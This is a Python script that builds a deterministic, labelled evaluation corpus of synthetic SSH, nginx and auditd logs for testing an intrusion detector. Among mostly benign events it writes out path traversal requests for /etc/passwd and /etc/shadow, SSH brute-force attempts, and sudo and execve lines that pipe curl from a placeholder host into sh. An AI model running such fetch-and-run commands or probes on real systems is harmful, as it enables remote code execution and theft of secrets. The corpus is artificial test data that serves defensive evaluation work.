#!/usr/bin/env python3
"""Generate the deterministic evaluation corpus in ``samples/``.

Produces ``auth.log``, ``nginx.log``, ``audit.log`` (realistic formats) plus
``manifest.json`` with per-line ground-truth labels. The corpus is fully
deterministic: re-running produces byte-identical output.

Design goals (see README "Evaluation"):
  * benign events outnumber malicious ones by more than 3x
  * tricky normal activity is included on purpose:
      - legitimate admin sudo (apt, systemctl, journalctl, ...)
      - failed login followed immediately by a successful login (typos)
      - normal crawler traffic (high volume, clean paths)
  * all IPs are documentation-range (TEST-NET-2/3), never real hosts

Timestamps: the internal timeline is UTC. nginx lines carry ``+0000``;
auth.log lines are rendered in local wall-clock time (CST = UTC-6) the way a
real US host would log them, so both parse to the same epochs.

Usage:  python scripts/generate_samples.py [output_dir]
"""

from __future__ import annotations

import json
import sys
from pathlib import Path

BASE_EPOCH = 1797638400  # 2026-12-19 00:00:00 UTC
HOST = "web-01"


def utc_epoch(h: int, m: int, s: int = 0) -> float:
    return BASE_EPOCH + h * 3600 + m * 60 + s


def nginx_stamp(h: int, m: int, s: int = 0) -> str:
    return f"[19/Dec/2026:{h:02d}:{m:02d}:{s:02d} +0000]"


class LogFile:
    def __init__(self) -> None:
        self.lines: list[str] = []
        self.labels: dict[str, dict] = {}

    def add(self, line: str, label: str | None = None, attack: str | None = None) -> None:
        self.lines.append(line)
        if label is not None:
            entry: dict = {"label": label}
            if attack:
                entry["attack"] = attack
            self.labels[str(len(self.lines))] = entry

    # -- auth.log helpers ---------------------------------------------------
    def ssh_failed(self, h, m, s, user, ip, pid, invalid=True):
        prefix = "invalid user " if invalid else ""
        self.add(
            f"Dec 19 " + _wall(h, m, s) + f" {HOST} sshd[{pid}]: "
            f"Failed password for {prefix}{user} from {ip} port {40000 + pid % 1000} ssh2"
        )

    def ssh_success(self, h, m, s, user, ip, pid):
        self.add(
            f"Dec 19 {_wall(h, m, s)} {HOST} sshd[{pid}]: "
            f"Accepted password for {user} from {ip} port {40000 + pid % 1000} ssh2"
        )

    def sudo(self, h, m, s, user, command, pid, run_as="root"):
        self.add(
            f"Dec 19 {_wall(h, m, s)} {HOST} sudo: {user} : TTY=pts/{pid % 10} ; "
            f"PWD=/home/{user} ; USER={run_as} ; COMMAND={command}"
        )

    # -- nginx helpers ------------------------------------------------------
    def http(self, h, m, s, ip, path, status, ua, size=612, method="GET"):
        self.add(
            f'{ip} - - {nginx_stamp(h, m, s)} "{method} {path} HTTP/1.1" '
            f'{status} {size} "-" "{ua}"'
        )

    # -- auditd helpers -----------------------------------------------------
    def execve(self, epoch, serial, argv, pid, uid):
        argc = len(argv)
        parts = " ".join(f'a{i}="{a}"' for i, a in enumerate(argv))
        self.add(
            f"type=EXECVE msg=audit({epoch}:{serial}): argc={argc} {parts} "
            f"pid={pid} uid={uid}"
        )

    def syscall_exec(self, epoch, serial, exe, pid, uid, success="yes"):
        self.add(
            f"type=SYSCALL msg=audit({epoch}:{serial}): arch=c000003e syscall=59 "
            f'success={success} exit=0 exe="{exe}" pid={pid} uid={uid}'
        )


def _wall(h: int, m: int, s: int) -> str:
    local = utc_epoch(h, m, s) - 6 * 3600
    lh = int(local // 3600) % 24
    lm = int(local % 3600 // 60)
    ls = int(local % 60)
    return f"{lh:02d}:{lm:02d}:{ls:02d}"


def build() -> tuple[dict[str, LogFile], dict]:
    auth = LogFile()
    nginx = LogFile()
    audit = LogFile()
    serial = 40

    # --- 15:00-15:01 UTC: normal browsing from an internal IP pool --------
    pool = ["203.0.113.100", "203.0.113.101", "203.0.113.102", "203.0.113.103", "203.0.113.104"]
    paths = ["/index.html", "/about.html", "/style.css", "/product/1", "/product/2"]
    for i in range(20):
        nginx.http(15, 0, i * 2, pool[i % len(pool)], paths[i % len(paths)], 200,
                   "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0")
    # mark the browsing block benign explicitly (lines 1..20)
    for i in range(1, 21):
        nginx.labels[str(i)] = {"label": "benign"}

    # --- 15:01-15:03: crawler A (Googlebot), 20 requests, clean paths -----
    for i in range(20):
        nginx.http(15, 1 + i // 60, (i * 6) % 60, "203.0.113.5", f"/page/{i + 1}", 200,
                   "Googlebot/2.1 (+http://www.google.com/bot.html)")
    for i in range(21, 41):
        nginx.labels[str(i)] = {"label": "benign"}

    # --- 15:05: typo pair #1 (failed then successful login) ---------------
    auth.ssh_failed(15, 5, 0, "vale", "203.0.113.10", 21500, invalid=False)
    auth.labels[str(len(auth.lines))] = {"label": "benign"}
    auth.ssh_success(15, 5, 8, "vale", "203.0.113.10", 21501)
    auth.labels[str(len(auth.lines))] = {"label": "benign"}

    # --- 15:20-15:22: SSH brute force burst #1 (203.0.113.66), 12 failures -
    users = ["admin", "root", "postgres", "oracle"]
    for i in range(12):
        auth.ssh_failed(15, 20, i * 8, users[i % len(users)], "203.0.113.66", 21510 + i)
        auth.labels[str(len(auth.lines))] = {"label": "malicious", "attack": "ssh_bruteforce"}

    # --- 15:25: path traversal scan (203.0.113.20), 6 requests ------------
    traversal = [
        ("/../../etc/passwd", 403),
        ("/%2e%2e%2f%2e%2e%2fetc/shadow", 403),
        ("/.env", 404),
        ("/.git/config", 404),
        ("/wp-config.php", 404),
        ("/../../etc/group", 403),
    ]
    for i, (path, status) in enumerate(traversal):
        nginx.http(15, 25, i * 5, "203.0.113.20", path, status, "curl/8.5.0", size=169)
        nginx.labels[str(len(nginx.lines))] = {"label": "malicious", "attack": "path_traversal"}

    # --- 15:30-15:31: crawler B (Bingbot), 12 requests ---------------------
    for i in range(12):
        nginx.http(15, 30, i * 5, "203.0.113.6", f"/post/{i + 1}", 200,
                   "Bingbot/2.0 (+http://www.bing.com/bingbot.htm)")
        nginx.labels[str(len(nginx.lines))] = {"label": "benign"}

    # --- 15:40-15:41: typo pairs #2-#4 --------------------------------------
    typo_pairs = [
        (15, 40, 0, "deploy", "203.0.113.11", 6),
        (15, 40, 30, "vale", "203.0.113.12", 11),
        (15, 41, 0, "ops", "203.0.113.10", 5),
    ]
    for h, m, s, user, ip, delta in typo_pairs:
        auth.ssh_failed(h, m, s, user, ip, 21530, invalid=False)
        auth.labels[str(len(auth.lines))] = {"label": "benign"}
        auth.ssh_success(h, m, s + delta, user, ip, 21531)
        auth.labels[str(len(auth.lines))] = {"label": "benign"}

    # --- 15:45-15:47: successful logins from internal hosts ----------------
    for i, (user, ip) in enumerate([("vale", "203.0.113.10"), ("deploy", "203.0.113.11"),
                                     ("ops", "203.0.113.12")]):
        auth.ssh_success(15, 45 + i, 0, user, ip, 21540 + i)
        auth.labels[str(len(auth.lines))] = {"label": "benign"}

    # --- 15:50-16:20: legitimate admin sudo (tricky benign) -----------------
    admin_sudo = [
        (15, 50, "/usr/bin/apt update"),
        (15, 52, "/usr/bin/systemctl restart nginx"),
        (15, 55, "/usr/bin/journalctl -u nginx -n 50"),
        (15, 58, "/usr/bin/tail -n 100 /var/log/auth.log"),
        (16, 2, "/usr/bin/certbot renew --dry-run"),
        (16, 8, "/usr/sbin/ufw status"),
        (16, 14, "/usr/bin/df -h"),
        (16, 20, "/usr/bin/less /var/log/syslog"),
    ]
    for i, (h, m, cmd) in enumerate(admin_sudo):
        auth.sudo(h, m, 0, "vale", cmd, 21550 + i)
        auth.labels[str(len(auth.lines))] = {"label": "benign"}

    # --- auditd: benign execve / syscall records interleaved ---------------
    benign_exec = [
        (utc_epoch(15, 2, 0), ["ls", "-la", "/tmp"], 9100, 1000),
        (utc_epoch(15, 22, 0), ["cat", "/var/log/nginx/access.log"], 9101, 33),
        (utc_epoch(15, 53, 0), ["systemctl", "status", "nginx"], 9102, 0),
        (utc_epoch(16, 2, 0), ["grep", "-c", "GET", "/var/log/nginx/access.log"], 9103, 1000),
        (utc_epoch(16, 12, 0), ["ps", "aux"], 9104, 1000),
    ]
    for epoch, argv, pid, uid in benign_exec:
        serial += 1
        audit.execve(epoch, serial, argv, pid, uid)
        audit.labels[str(len(audit.lines))] = {"label": "benign"}
    for epoch, exe, pid, uid in [
        (utc_epoch(15, 53, 30), "/usr/bin/certbot", 9105, 0),
        (utc_epoch(16, 13, 0), "/usr/sbin/nginx", 9106, 0),
    ]:
        serial += 1
        audit.syscall_exec(epoch, serial, exe, pid, uid)
        audit.labels[str(len(audit.lines))] = {"label": "benign"}

    # --- 16:00: sudo abuse (compromised www-data pipes curl into sh) -------
    auth.sudo(16, 0, 0, "www-data",
              "/bin/sh -c /usr/bin/curl http://203.0.113.99/payload.sh | /bin/sh", 21560)
    auth.labels[str(len(auth.lines))] = {"label": "malicious", "attack": "sudo_abuse"}
    serial += 1
    audit.execve(utc_epoch(16, 0, 5), serial,
                 ["sh", "-c", "curl http://203.0.113.99/p.sh|sh"], 9107, 33)
    audit.labels[str(len(audit.lines))] = {"label": "malicious", "attack": "sudo_abuse"}

    # --- 16:05-16:15: more benign browsing ----------------------------------
    for i in range(15):
        nginx.http(16, 5, i * 4, pool[i % len(pool)], paths[i % len(paths)], 200,
                   "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0")
        nginx.labels[str(len(nginx.lines))] = {"label": "benign"}
    for i in range(10):
        nginx.http(16, 15, i * 6, pool[(i + 2) % len(pool)], paths[(i + 1) % len(paths)], 200,
                   "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Safari/605.1.15")
        nginx.labels[str(len(nginx.lines))] = {"label": "benign"}

    # --- 16:10-16:11: SSH brute force burst #2 (203.0.113.77), 5 failures --
    for i, user in enumerate(["root", "admin", "test", "root", "admin"]):
        auth.ssh_failed(16, 10, i * 10, user, "203.0.113.77", 21570 + i)
        auth.labels[str(len(auth.lines))] = {"label": "malicious", "attack": "ssh_bruteforce"}

    manifest = {
        "generated_by": "scripts/generate_samples.py",
        "note": "Deterministic corpus. Timestamps: internal timeline is UTC; "
                "auth.log renders local wall clock (CST=UTC-6), nginx uses +0000.",
        "files": [
            {"path": "auth.log", "source": "authlog", "labels": auth.labels},
            {"path": "nginx.log", "source": "nginx", "labels": nginx.labels},
            {"path": "audit.log", "source": "auditd", "labels": audit.labels},
        ],
    }
    return {"auth.log": auth, "nginx.log": nginx, "audit.log": audit}, manifest


def main() -> int:
    out_dir = Path(sys.argv[1]) if len(sys.argv) > 1 else Path(__file__).resolve().parents[1] / "samples"
    out_dir.mkdir(parents=True, exist_ok=True)
    files, manifest = build()

    malicious = benign = 0
    for name, lf in files.items():
        (out_dir / name).write_text("\n".join(lf.lines) + "\n", encoding="utf-8")
        for entry in lf.labels.values():
            if entry["label"] == "malicious":
                malicious += 1
            else:
                benign += 1
    (out_dir / "manifest.json").write_text(json.dumps(manifest, indent=2) + "\n", encoding="utf-8")

    ratio = benign / malicious if malicious else float("inf")
    print(f"wrote {sum(len(lf.lines) for lf in files.values())} events to {out_dir}")
    print(f"malicious={malicious} benign={benign} ratio={ratio:.2f}x")
    if ratio < 3.0:
        print("ERROR: benign set must be at least 3x the malicious set", file=sys.stderr)
        return 1
    print("corpus meets the >=3x benign requirement")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())